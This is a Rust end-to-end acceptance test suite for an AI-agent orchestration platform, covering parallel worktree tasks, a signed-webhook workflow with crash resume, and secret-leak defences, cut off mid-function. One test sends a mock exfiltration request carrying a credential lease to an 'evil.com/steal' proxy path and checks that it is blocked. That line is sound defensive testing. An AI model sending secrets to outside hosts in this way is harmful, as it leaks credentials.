//! End-to-End Security, Concurrency, & Self-Update Acceptance Suite (`T7.4`).
//!
//! Verifies all 7 non-negotiable architectural & security invariants plus all 5 v1.0-mac
//! release gate scenarios offline in isolated `TempDir` workspaces.

use anyhow::{Context, Result};
use axum::body::Body;
use axum::http::{Request, StatusCode};
use bs_core::{
    webhook_router, AllowAllV1PolicyGate, ApprovalGate, BoxFuture, CancellationToken,
    ChangeSubmissionOutcome, IntegrationDispatcher, ManualTestClock, ProposedFileChange,
    RegisteredProject, ReloadNotification, SessionExecutor, SessionScheduler, SessionTurnContext,
    SessionTurnResult, TriggerScheduler, UserApprovalDecision, WebhookHookConfig, WebhookState,
    WorldHub,
};
use bs_harnesses::{AgentRunner, HarnessEvent, TurnOutcome, TurnRequest};
use bs_mcp::{
    bridge_stdio_with_stream, serve_mcp_stream, AppRequestChangeParams, CallToolResult,
    ContextListMountsParams, ContextReadParams, ContextSearchParams, CoreMcpBackend,
    GroupChatAckParams, GroupChatPostParams, GroupChatReadParams, ListBotsParams, McpServer,
    McpSessionPrincipal, McpToolDefinition, MemoryAppendParams, MemorySearchParams,
    SessionCancelParams, SessionListParams, SessionSteerParams, SpawnTaskParams,
    SubagentCancelParams, SubagentSpawnParams, SubagentStatusParams, ToolsListResult,
    WorkflowDefineParams, WorkflowListParams, WorkflowRunParams, WriteProjectNoteParams,
};
use bs_plugins::overlay::copy_dir_recursive;
use bs_plugins::{
    run_package_verification, DiffSanitizer, ExtensionKind, ExtensionManifest, OverlayResolver,
    PackageLayer, RedactionKind, WorkflowEngine, WorkflowExecContext, WorkflowRunStatus,
    WorkflowSpec,
};
use bs_proto::{
    BotId, BotManifest, ContextMountSpec, NodeId, PolicyAction, PolicyCheckContext, PolicyDecision,
    PolicyGate, ProjectId, ProjectManifest, SessionId, SessionKind, SessionState, TriggerAction,
    TriggerProvenance, TriggerSpec,
};
use bs_sandbox::{
    generate_seatbelt_profile, DirectUnsandboxedTestRunner, MergeOutcome, NoopScrubber,
    SandboxSpec, WorktreeManager,
};
use bs_storage::{ChangeRequestStatus, ConfigTrustVerifier, StorageDb};
use bs_vault::{
    credential_gateway_router, CredentialGatewayState, HttpBoxFuture, HttpExchangeTransport,
    InMemorySecretStore, RawHttpResponse, ResolvedHttpRequest, ScrubbingReader, SecretLeaseManager,
    SecretScrubber, SecretSinkPolicy, SecretStore, VaultError, VaultHttpClient,
    HEADER_SESSION_AUTH,
};
use hmac::{Hmac, Mac};
use serde_json::json;
use sha2::Sha256;
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use tempfile::TempDir;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::process::Command;
use tokio::sync::{mpsc, Notify};
use tower::ServiceExt;

// ---------------------------------------------------------------------------
// Shared Git & Helpers
// ---------------------------------------------------------------------------

async fn run_git(repo: &Path, args: &[&str]) -> Result<String> {
    let output = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(args)
        .output()
        .await?;
    if !output.status.success() {
        anyhow::bail!(
            "git {:?} failed: {}",
            args,
            String::from_utf8_lossy(&output.stderr)
        );
    }
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

async fn init_temp_git_repo() -> Result<TempDir> {
    let dir = TempDir::new()?;
    let root = dir.path();
    run_git(root, &["init", "-b", "main"]).await?;
    run_git(root, &["config", "user.name", "Bot Swarm Acceptance"]).await?;
    run_git(root, &["config", "user.email", "e2e@botswarm.local"]).await?;
    tokio::fs::write(root.join("README.md"), "# Acme Billing\n").await?;
    run_git(root, &["add", "README.md"]).await?;
    run_git(root, &["commit", "-m", "initial commit"]).await?;
    Ok(dir)
}

fn sign_github_hmac_hex(secret: &[u8], body: &[u8]) -> String {
    let mut mac = Hmac::<Sha256>::new_from_slice(secret).expect("valid hmac key");
    mac.update(body);
    hex::encode(mac.finalize().into_bytes())
}

fn encode_base64_standard(input: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(input.len().div_ceil(3) * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let triple = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((triple >> 18) & 0x3f) as usize] as char);
        out.push(TABLE[((triple >> 12) & 0x3f) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[((triple >> 6) & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(triple & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn encode_url_component(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for &b in input.as_bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

// ---------------------------------------------------------------------------
// Test 1: Unblocked `chat` -> Parallel Worktree `task`s & Clean Merge
// ---------------------------------------------------------------------------

struct WorktreeTaskExecutor {
    release_tasks: Arc<Notify>,
    tasks_entered: Arc<AtomicUsize>,
    worktrees_seen: Mutex<HashMap<SessionId, PathBuf>>,
}

impl WorktreeTaskExecutor {
    fn new() -> Self {
        Self {
            release_tasks: Arc::new(Notify::new()),
            tasks_entered: Arc::new(AtomicUsize::new(0)),
            worktrees_seen: Mutex::new(HashMap::new()),
        }
    }
}

impl SessionExecutor for WorktreeTaskExecutor {
    fn execute_turn(
        &self,
        ctx: SessionTurnContext,
        cancel: CancellationToken,
    ) -> BoxFuture<'_, bs_core::Result<SessionTurnResult>> {
        Box::pin(async move {
            match ctx.kind {
                SessionKind::Chat => Ok(SessionTurnResult::completed(format!(
                    "chat-ok: {}",
                    ctx.input_prompt
                ))),
                SessionKind::Task | SessionKind::Automation => {
                    self.tasks_entered.fetch_add(1, Ordering::SeqCst);
                    if let Some(wt_path) = ctx.worktree_path.clone() {
                        self.worktrees_seen
                            .lock()
                            .unwrap_or_else(|p| p.into_inner())
                            .insert(ctx.session_id.clone(), wt_path.clone());

                        // Wait until released so both worktree slots stay saturated while chat runs.
                        tokio::select! {
                            _ = self.release_tasks.notified() => {}
                            _ = cancel.cancelled() => {
                                return Err(bs_core::CoreError::Cancelled);
                            }
                        }

                        // Modify a file unique to this task and commit inside its TaskWorktree.
                        let file_name = if ctx.title.contains("Alpha") {
                            "alpha.rs"
                        } else if ctx.title.contains("Beta") {
                            "beta.rs"
                        } else {
                            "gamma.rs"
                        };
                        tokio::fs::write(wt_path.join(file_name), format!("// {}\n", ctx.title))
                            .await
                            .map_err(bs_core::CoreError::Io)?;

                        run_git(&wt_path, &["add", file_name])
                            .await
                            .map_err(|e| bs_core::CoreError::ExecutorFailed(e.to_string()))?;
                        run_git(&wt_path, &["commit", "-m", &format!("feat: {}", ctx.title)])
                            .await
                            .map_err(|e| bs_core::CoreError::ExecutorFailed(e.to_string()))?;
                    }
                    Ok(SessionTurnResult::completed(format!(
                        "committed: {}",
                        ctx.title
                    )))
                }
            }
        })
    }
}

#[tokio::test]
async fn e2e_unblocked_chat_spawns_parallel_worktree_tasks_and_merges() -> Result<()> {
    let tmp = TempDir::new()?;
    let repo = init_temp_git_repo().await?;
    let db = StorageDb::open_and_migrate(tmp.path().join("state.db")).await?;
    let node_id = NodeId::new("node_e2e");
    let hub = Arc::new(WorldHub::with_local_node_id(node_id.clone()));
    let gate = Arc::new(AllowAllV1PolicyGate::new(db.clone()));
    let wt_mgr = Arc::new(WorktreeManager::new());
    let exec = Arc::new(WorktreeTaskExecutor::new());

    let scheduler = SessionScheduler::new(
        node_id,
        db.clone(),
        Arc::clone(&hub),
        gate,
        Arc::clone(&exec) as Arc<dyn SessionExecutor>,
        Arc::clone(&wt_mgr),
    );

    let project_id = ProjectId::new("proj_billing");
    let bot_id = BotId::new("bot_main");
    let worktrees_base = tmp.path().join("worktrees");

    scheduler.register_project(RegisteredProject {
        project_id: project_id.clone(),
        name: "Acme Billing".to_owned(),
        manifest: ProjectManifest {
            icon: None,
            project_id: project_id.clone(),
            name: "Acme Billing".to_owned(),
            bots: Vec::new(),
            context: vec![ContextMountSpec::LocalDir {
                path: repo.path().to_path_buf(),
                label: Some("repo".to_owned()),
            }],
        },
        repo_root: Some(repo.path().to_path_buf()),
        worktrees_base_dir: Some(worktrees_base.clone()),
    });

    scheduler.register_bot(
        Some(project_id.clone()),
        bot_id.clone(),
        BotManifest {
            id: Some(bot_id.clone()),
            name: "Main".to_owned(),
            role: Some("Engineer".to_owned()),
            harness: "claude".to_owned(),
            max_concurrent_sessions: 2,
            triggers: Vec::new(),
            allowed_secrets: Vec::new(),
            cli_mode: None,
            model: None,
            effort: None,
            coordinator: false,
        },
        None,
    );

    let mut cb_rx = scheduler.subscribe_task_callbacks();
    let chat_id = scheduler
        .start_chat_session(
            Some(project_id),
            Some(bot_id),
            Some("dm:bot_main".to_owned()),
            "Interactive Command Bridge".to_owned(),
            None,
        )
        .await?;

    // Saturate max_concurrent_sessions = 2 with Alpha & Beta isolated worktree tasks + 3rd Queued task Gamma.
    let task_alpha = scheduler
        .spawn_task_from_chat(
            &chat_id,
            "Alpha Tax Fix".to_owned(),
            "Implement alpha.rs".to_owned(),
            vec!["README.md".to_owned()],
            true,
            None,
        )
        .await?;
    let task_beta = scheduler
        .spawn_task_from_chat(
            &chat_id,
            "Beta Tax Fix".to_owned(),
            "Implement beta.rs".to_owned(),
            vec!["README.md".to_owned()],
            true,
            None,
        )
        .await?;
    let task_gamma = scheduler
        .spawn_task_from_chat(
            &chat_id,
            "Gamma Cleanup".to_owned(),
            "Implement gamma.rs".to_owned(),
            vec![],
            true,
            None,
        )
        .await?;

    // Wait until 2 tasks are Thinking and Gamma is Queued.
    let deadline = Instant::now() + Duration::from_secs(3);
    loop {
        let snap = hub.snapshot();
        let sa = snap
            .sessions
            .iter()
            .find(|s| s.id == task_alpha)
            .map(|s| s.state);
        let sb = snap
            .sessions
            .iter()
            .find(|s| s.id == task_beta)
            .map(|s| s.state);
        let sg = snap
            .sessions
            .iter()
            .find(|s| s.id == task_gamma)
            .map(|s| s.state);
        if sa == Some(SessionState::Thinking)
            && sb == Some(SessionState::Thinking)
            && sg == Some(SessionState::Queued)
        {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "timed out waiting for 2 Thinking + 1 Queued"
        );
        tokio::time::sleep(Duration::from_millis(5)).await;
    }

    // Send 3 concurrent chat turns while the background pool is saturated -> each MUST complete <100ms!
    let chat_futures = (1..=3).map(|i| {
        let sched_ref = &scheduler;
        let cid = &chat_id;
        async move {
            let t0 = Instant::now();
            let res = sched_ref
                .run_chat_turn(cid, format!("Concurrent question #{i}"))
                .await?;
            let elapsed = t0.elapsed();
            anyhow::ensure!(
                elapsed < Duration::from_millis(100),
                "chat turn #{i} took {elapsed:?}, expected <100ms"
            );
            Ok::<_, anyhow::Error>(res)
        }
    });
    let chat_results = futures_util::future::try_join_all(chat_futures).await?;
    assert_eq!(chat_results.len(), 3);

    // Release Alpha & Beta -> then release Gamma when it enters.
    exec.release_tasks.notify_waiters();
    let deadline = Instant::now() + Duration::from_secs(3);
    while exec.tasks_entered.load(Ordering::SeqCst) < 3 {
        assert!(Instant::now() < deadline, "task gamma did not enter");
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    exec.release_tasks.notify_waiters();

    // Collect all 3 TaskCallbackEvents on `origin_session_id` (`chat_id`).
    let mut completed_callbacks = Vec::new();
    for _ in 0..3 {
        let (origin, ev) = tokio::time::timeout(Duration::from_secs(3), cb_rx.recv()).await??;
        assert_eq!(origin, chat_id);
        assert_eq!(ev.status, SessionState::Completed);
        completed_callbacks.push(ev);
    }
    assert_eq!(completed_callbacks.len(), 3);

    // Merge Alpha and Beta worktree branches cleanly back into `main`.
    for task_id in [&task_alpha, &task_beta] {
        let rec = db
            .sessions()
            .get_session(task_id)
            .await?
            .context("missing task record")?;
        let wt = bs_sandbox::TaskWorktree {
            session_id: rec.session_id,
            bot_id: rec.bot_id.context("missing bot_id")?,
            branch_name: rec.worktree_branch.context("missing worktree_branch")?,
            worktree_path: PathBuf::from(rec.worktree_path.context("missing worktree_path")?),
            base_commit: String::new(),
        };
        let outcome = wt_mgr
            .merge_worktree_fast_forward_or_check(repo.path(), &wt)
            .await?;
        assert!(
            matches!(outcome, MergeOutcome::MergedCleanly { .. }),
            "expected MergedCleanly, got {outcome:?}"
        );
    }

    assert!(repo.path().join("alpha.rs").exists());
    assert!(repo.path().join("beta.rs").exists());
    Ok(())
}

// ---------------------------------------------------------------------------
// Test 2: Signed Webhook -> Looping WorkflowEngine -> Crash Resume
// ---------------------------------------------------------------------------

struct CountingWorkflowAgent {
    calls: Arc<AtomicU32>,
}

impl AgentRunner for CountingWorkflowAgent {
    fn run_turn<'a>(
        &'a self,
        req: TurnRequest,
        _events_tx: mpsc::Sender<HarnessEvent>,
        _cancel: CancellationToken,
    ) -> bs_harnesses::BoxFuture<'a, bs_harnesses::Result<TurnOutcome>> {
        let calls = Arc::clone(&self.calls);
        Box::pin(async move {
            calls.fetch_add(1, Ordering::SeqCst);
            std::fs::write(req.workspace_root.join("fix.txt"), "patched = true\n")
                .map_err(bs_harnesses::HarnessError::Io)?;
            Ok(TurnOutcome {
                final_message: "step1-complete".to_owned(),
                external_session_id: None,
                tool_calls_executed: 1,
                cancelled: false,
            })
        })
    }
}

#[tokio::test]
async fn e2e_webhook_triggers_durable_looping_workflow_and_resumes_after_crash() -> Result<()> {
    let tmp = TempDir::new()?;
    let repo = init_temp_git_repo().await?;
    let db_path = tmp.path().join("state.db");
    let db = StorageDb::open_and_migrate(&db_path).await?;
    let node_id = NodeId::new("node_e2e");
    let hub = Arc::new(WorldHub::with_local_node_id(node_id.clone()));
    let gate = Arc::new(AllowAllV1PolicyGate::new(db.clone()));

    struct NoopCoreExec;
    impl SessionExecutor for NoopCoreExec {
        fn execute_turn(
            &self,
            ctx: SessionTurnContext,
            _cancel: CancellationToken,
        ) -> BoxFuture<'_, bs_core::Result<SessionTurnResult>> {
            Box::pin(async move { Ok(SessionTurnResult::completed(ctx.title)) })
        }
    }

    let sess_sched = Arc::new(SessionScheduler::new(
        node_id.clone(),
        db.clone(),
        Arc::clone(&hub),
        gate.clone(),
        Arc::new(NoopCoreExec),
        Arc::new(WorktreeManager::new()),
    ));
    let clock = Arc::new(ManualTestClock::new(1_767_225_600_000));
    let paused = Arc::new(AtomicBool::new(false));
    let dispatcher = Arc::new(IntegrationDispatcher::new(
        node_id.clone(),
        db.clone(),
        sess_sched,
        gate,
        clock.clone(),
        paused,
    ));

    let bot_id = BotId::new("bot_release");
    dispatcher.register_trusted_manifest(
        None,
        bot_id.clone(),
        &BotManifest {
            id: Some(bot_id.clone()),
            name: "Release".to_owned(),
            role: None,
            harness: "claude".to_owned(),
            max_concurrent_sessions: 2,
            triggers: vec![TriggerSpec::Integration {
                id: Some("pr_merged".to_owned()),
                connector: "github".to_owned(),
                event: "pull_request.merged".to_owned(),
                filter: Some(json!({ "pull_request": { "merged": true } })),
                cooldown_sec: None,
                action: TriggerAction::Workflow {
                    workflow: "pr-verify-loop".to_owned(),
                    params: None,
                },
            }],
            allowed_secrets: Vec::new(),
            cli_mode: None,
            model: None,
            effort: None,
            coordinator: false,
        },
    );

    let store = Arc::new(InMemorySecretStore::new());
    store.put_secret("gh_hook", "whsec_test_999".to_owned().into())?;
    let wh_state = Arc::new(WebhookState::new(store, Arc::clone(&dispatcher), clock));
    wh_state.register_hook("github", "repo1", WebhookHookConfig::new("gh_hook"));
    let app = webhook_router(wh_state);

    let mut wf_rx = dispatcher.subscribe_workflows();

    let gh_payload = serde_json::to_vec(&json!({
        "action": "closed",
        "pull_request": { "number": 77, "merged": true }
    }))?;
    let sig = format!(
        "sha256={}",
        sign_github_hmac_hex(b"whsec_test_999", &gh_payload)
    );
    let resp = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/webhooks/github/repo1")
                .header("x-github-event", "pull_request")
                .header("x-hub-signature-256", sig)
                .body(Body::from(gh_payload))?,
        )
        .await?;
    assert_eq!(resp.status(), StatusCode::ACCEPTED);

    let wf_event = wf_rx.try_recv()?;
    assert_eq!(wf_event.workflow_id, "pr-verify-loop");
    let session_id = wf_event.session_id;
    let sess = db
        .sessions()
        .get_session(&session_id)
        .await?
        .context("automation session persisted")?;
    assert_eq!(sess.kind, SessionKind::Automation);
    assert_eq!(
        sess.trigger_provenance,
        Some(TriggerProvenance::ExternalIntegration {
            connector: "github".to_owned(),
            verified_signature: true,
        })
    );

    // Build durable workflow: AgentPrompt -> Loop (fails iter 1, passes iter 2) -> HumanApproval -> GitCommit.
    let marker = repo.path().join(".loop_once");
    let loop_script = format!(
        "if [ -f '{}' ]; then echo 'OK'; exit 0; else touch '{}'; exit 1; fi",
        marker.display(),
        marker.display()
    );
    let spec = WorkflowSpec::from_yaml(&format!(
        r#"
id: pr-verify-loop
name: PR Verify Loop
max_loop_iterations: 5
steps:
  - type: agent_prompt
    id: step1_patch
    title: Apply patch
    prompt_template: "Patch PR"
    output_var: summary
  - type: loop
    id: verify_loop
    until_expr:
      op: exit_code_zero
      step_id: run_check
    max_iterations: 3
    step_timeout_sec: 10
    body:
      - type: exec
        id: run_check
        title: Verify check
        program: sh
        args: ["-c", {script_json}]
        allow_nonzero: true
  - type: human_approval
    id: deploy_gate
    title: Confirm commit
    prompt_template: "Commit {{{{vars.summary}}}}?"
  - type: git_commit
    id: commit_fix
    title: Commit fix
    message_template: "chore: {{{{vars.summary}}}}"
    add_all_tracked: false
"#,
        script_json = serde_json::to_string(&loop_script)?
    ))?;

    let step1_calls = Arc::new(AtomicU32::new(0));
    let principal = McpSessionPrincipal {
        node_id,
        project_id: None,
        bot_id: Some(bot_id),
        session_id: session_id.clone(),
        session_kind: SessionKind::Automation,
        trigger_provenance: TriggerProvenance::ExternalIntegration {
            connector: "github".to_owned(),
            verified_signature: true,
        },
        subagent_id: None,
        coordinator: false,
    };

    let paused_run_id = {
        let engine = WorkflowEngine::new(db.workflows());
        let ctx = WorkflowExecContext {
            principal: principal.clone(),
            workspace_root: repo.path().to_path_buf(),
            sandbox_runner: Arc::new(DirectUnsandboxedTestRunner::new_for_tests()),
            agent_runner: Arc::new(CountingWorkflowAgent {
                calls: Arc::clone(&step1_calls),
            }),
            scrubber: Arc::new(NoopScrubber),
            default_harness: "claude".to_owned(),
            events_tx: None,
            cancel: CancellationToken::new(),
        };
        let outcome = engine
            .run_workflow(&spec, &session_id, json!({}), &ctx)
            .await?;
        assert_eq!(outcome.status, WorkflowRunStatus::WaitingInput);
        assert_eq!(outcome.paused_at_step.as_deref(), Some("deploy_gate"));
        assert_eq!(step1_calls.load(Ordering::SeqCst), 1);

        // Stage fix.txt before git_commit resumes (add_all_tracked=false commits staged/tracked changes).
        run_git(repo.path(), &["add", "fix.txt"]).await?;
        outcome.run_id
    };

    // Simulate crash & daemon restart by opening a fresh StorageDb + WorkflowEngine.
    drop(db);
    let db_restarted = StorageDb::open_and_migrate(&db_path).await?;
    let engine_restarted = WorkflowEngine::new(db_restarted.workflows());
    engine_restarted
        .approve_human_step(&paused_run_id, "deploy_gate", true)
        .await?;

    let ctx_restarted = WorkflowExecContext {
        principal,
        workspace_root: repo.path().to_path_buf(),
        sandbox_runner: Arc::new(DirectUnsandboxedTestRunner::new_for_tests()),
        agent_runner: Arc::new(CountingWorkflowAgent {
            calls: Arc::clone(&step1_calls),
        }),
        scrubber: Arc::new(NoopScrubber),
        default_harness: "claude".to_owned(),
        events_tx: None,
        cancel: CancellationToken::new(),
    };

    let mut specs_map = HashMap::new();
    specs_map.insert(spec.id.clone(), spec);
    let resumed = engine_restarted
        .resume_incomplete_workflows(&session_id, &specs_map, &ctx_restarted)
        .await?;
    assert_eq!(resumed.len(), 1);
    assert_eq!(resumed[0].status, WorkflowRunStatus::Completed);

    // Step 1 MUST NOT have re-executed after restart!
    assert_eq!(step1_calls.load(Ordering::SeqCst), 1);
    let commit_msg = run_git(repo.path(), &["log", "-1", "--pretty=%s"]).await?;
    assert_eq!(commit_msg.trim(), "chore: step1-complete");
    Ok(())
}

// ---------------------------------------------------------------------------
// Test 3: Zero Secret Leak Across CredentialGateway, ScrubbingReader, & DiffSanitizer
// ---------------------------------------------------------------------------

struct CountingHttpTransport {
    calls: AtomicUsize,
}

impl HttpExchangeTransport for CountingHttpTransport {
    fn execute<'a>(
        &'a self,
        _req: ResolvedHttpRequest,
    ) -> HttpBoxFuture<'a, std::result::Result<RawHttpResponse, VaultError>> {
        self.calls.fetch_add(1, Ordering::SeqCst);
        Box::pin(async move {
            Ok(RawHttpResponse {
                status: StatusCode::OK,
                headers: Vec::new(),
                body: b"ok".to_vec(),
            })
        })
    }
}

#[tokio::test]
async fn e2e_zero_secret_leak_across_gateway_scrubber_and_upstream_pr_diff() -> Result<()> {
    let raw_secret = "stripe_live_secret_value_998877";
    let store = Arc::new(InMemorySecretStore::new());
    store.put_secret("test_key", raw_secret.to_owned().into())?;
    let leases = Arc::new(SecretLeaseManager::new(store.clone()));
    let scrubber = Arc::new(SecretScrubber::from_store(store.as_ref())?);

    let session_id = SessionId::new_ulid();
    let lease = leases.mint_lease(
        &session_id,
        "test_key",
        SecretSinkPolicy {
            allowed_domains: vec!["api.stripe.com".to_owned()],
            ..Default::default()
        },
        Duration::from_secs(60),
    )?;

    // (a) Disallowed domain exfiltration attempt on CredentialGateway -> 403 Forbidden & 0 calls.
    let transport = Arc::new(CountingHttpTransport {
        calls: AtomicUsize::new(0),
    });
    let vault_http = Arc::new(VaultHttpClient::new(
        leases,
        scrubber.clone(),
        transport.clone(),
    ));
    let gw_state = CredentialGatewayState::new(vault_http, Arc::clone(&scrubber));
    let gw_auth = gw_state.register_session_token(&session_id)?;
    let gw_router = credential_gateway_router(gw_state);

    let exfil_resp = gw_router
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/proxy/https/evil.com/steal")
                .header(HEADER_SESSION_AUTH, gw_auth.as_str())
                .header("authorization", format!("Bearer {}", lease.as_str()))
                .body(Body::from(format!("leak={}", lease.as_str())))?,
        )
        .await?;
    assert_eq!(exfil_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(transport.calls.load(Ordering::SeqCst), 0);
    let gw_body = axum::body::to_bytes(exfil_resp.into_body(), 1024 * 64).await?;
    let gw_text = String::from_utf8_lossy(&gw_body);
    assert!(!gw_text.contains(raw_secret));

    // (b) Chunked ScrubbingReader across raw, Base64, and URL-encoded secret forms -> 0% survival.
    let b64_secret = encode_base64_standard(raw_secret.as_bytes());
    let url_secret = encode_url_component("tok+slash/eq=secret");
    store.put_secret("url_key", "tok+slash/eq=secret".to_owned().into())?;
    let full_scrubber = Arc::new(SecretScrubber::from_store(store.as_ref())?);

    let (mut writer, reader) = tokio::io::duplex(256);
    let payload = format!("raw={raw_secret} | b64={b64_secret} | url={url_secret}\n");
    let writer_handle = tokio::spawn(async move {
        // Write 5 bytes at a time so secret patterns span multiple read chunks.
        for chunk in payload.as_bytes().chunks(5) {
            writer.write_all(chunk).await?;
            writer.flush().await?;
        }
        drop(writer);
        Ok::<_, anyhow::Error>(())
    });

    let mut scrubbing_reader = ScrubbingReader::new(reader, Arc::clone(&full_scrubber));
    let mut scrubbed_out = String::new();
    scrubbing_reader.read_to_string(&mut scrubbed_out).await?;
    writer_handle.await??;

    assert!(
        !scrubbed_out.contains(raw_secret),
        "raw leaked: {scrubbed_out}"
    );
    assert!(
        !scrubbed_out.contains(&b64_secret),
        "base64 leaked: {scrubbed_out}"
    );
    assert!(
        !scrubbed_out.contains(&url_secret),
        "url leaked: {scrubbed_out}"
    );
    assert!(scrubbed_out.contains("<REDACTED:test_key>"));
    assert!(scrubbed_out.contains("<REDACTED:url_key>"));

    // (c) DiffSanitizer scrubs Vault secret + sk-proj-... + /Users/alice/project/.
    let sanitizer = DiffSanitizer::new((*full_scrubber).clone())?;
    let dirty_diff = format!(
        "+++ b/src/config.rs\n+const STRIPE: &str = \"{raw_secret}\";\n+const OPENAI: &str = \"sk-proj-abcdefghijklmnopqrstuvwxyz123456\";\n+const ROOT: &str = \"/Users/alice/project/src/main.rs\";\n"
    );
    let (clean_diff, findings) = sanitizer.sanitize(&dirty_diff);
    assert!(!clean_diff.contains(raw_secret));
    assert!(!clean_diff.contains("sk-proj-"));
    assert!(!clean_diff.contains("/Users/alice/"));
    assert!(clean_diff.contains("$HOME/project/src/main.rs"));
    assert!(findings
        .iter()
        .any(|f| f.kind == RedactionKind::VaultSecret));
    assert!(findings
        .iter()
        .any(|f| f.kind == RedactionKind::ApiKeyOrToken));
    assert!(findings
        .iter()
        .any(|f| f.kind == RedactionKind::LocalHomePath));
    Ok(())
}

// ---------------------------------------------------------------------------
// Test 4: Config Hash-Pinning, Seatbelt Rules, & the `bot.*` MCP Namespace Invariant
// ---------------------------------------------------------------------------

struct DummyMcpBackend {
    injected_extra: Vec<McpToolDefinition>,
}

impl CoreMcpBackend for DummyMcpBackend {
    fn environment_info<'a>(
        &'a self,
        p: &'a McpSessionPrincipal,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "node": p.node_id })) })
    }
    fn list_bots<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: ListBotsParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "bots": [] })) })
    }
    fn group_chat_read<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: GroupChatReadParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "messages": [] })) })
    }
    fn group_chat_post<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: GroupChatPostParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "posted": true })) })
    }
    fn group_chat_ack_no_reply<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: GroupChatAckParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "acked": true })) })
    }
    fn session_spawn_task<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SpawnTaskParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "spawned": true })) })
    }
    fn session_list<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SessionListParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "sessions": [] })) })
    }
    fn session_steer<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SessionSteerParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "steered": true })) })
    }
    fn session_cancel<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SessionCancelParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "cancelled": true })) })
    }
    fn subagent_spawn<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SubagentSpawnParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "ok": true })) })
    }
    fn subagent_status<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SubagentStatusParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "subagents": [] })) })
    }
    fn subagent_cancel<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: SubagentCancelParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "cancelled": true })) })
    }
    fn memory_append<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: MemoryAppendParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "appended": true })) })
    }
    fn memory_search<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: MemorySearchParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "hits": [] })) })
    }
    fn context_list_mounts<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: ContextListMountsParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "mounts": [] })) })
    }
    fn context_search<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: ContextSearchParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "results": [] })) })
    }
    fn context_read<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: ContextReadParams,
